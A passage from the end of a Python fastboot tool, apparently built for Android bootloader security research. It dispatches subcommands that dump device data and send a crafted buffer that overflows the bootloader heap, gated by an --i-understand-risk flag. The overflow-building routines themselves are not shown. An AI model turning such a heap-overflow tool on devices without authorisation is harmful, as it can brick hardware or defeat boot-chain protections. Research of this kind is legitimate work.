                print("cmd failed: %s" % e, file=sys.stderr)
                raise SystemExit(2)
        finally:
            if logger is not None:
                logger.close()
        print("reply -> %r %r" % (tag, payload))
        if tag == b"FAIL":
            raise SystemExit(1)
        return

    if a.what == "dump":
        fb = FastbootRaw(timeout_ms=a.timeout_ms)
        try:
            results = fb.dump(cmd=a.cmd, out_dir=a.out_dir, out_file=a.out,
                              chunk_size=a.chunk_size, max_bytes=a.max_bytes,
                              raw_log=a.raw_log, verbose=a.verbose)
        except (IOError, OSError, ValueError) as e:
            print("dump failed: %s" % e, file=sys.stderr)
            raise SystemExit(1)
        for r in results:
            print("dumped %s: %d bytes -> %s" % (r["name"], r["written"], r["path"]))
        return

    if a.what == "overflow":
        if not a.i_understand_risk:
            print("refusing: overflow overwrites ABL heap above RX; pass --i-understand-risk "
                  "(and only when the live-test plan says go)", file=sys.stderr)
            raise SystemExit(3)
        if a.payload_file and a.fill is not None:
            ap.error("use either --payload-file or --fill, not both")
        if a.payload_file and a.cmd is not None:
            ap.error("use either --payload-file or --cmd/--fill, not both")
        try:
            patches = [parse_patch_spec(p) for p in a.patch]
            payload = Path(a.payload_file).read_bytes() if a.payload_file else None
            if payload is not None:
                cmd = None
                size = a.size if a.size is not None else len(payload)
                fill = 0x41
            else:
                cmd = a.cmd if a.cmd is not None else "getvar:max-download-size"
                size = a.size if a.size is not None else DEFAULT_OVERFLOW_SIZE
                fill = a.fill if a.fill is not None else 0x41
            buf = build_overflow_buffer(cmd=cmd, size=size, fill=fill, patches=patches,
                                        payload=payload)
            validate_overflow_transfer(len(buf))
        except (OSError, ValueError) as e:
            print("error: %s" % e, file=sys.stderr)
            raise SystemExit(2)
        fb = FastbootRaw(timeout_ms=a.timeout_ms)
        tag, resp = fb.send_overflow_buffer(buf, chunk=a.chunk, arm_first=not a.no_arm_first,
                                            verbose=a.verbose)
        print("reply -> %r %r" % (tag, resp))
        return


if __name__ == "__main__":
    main()
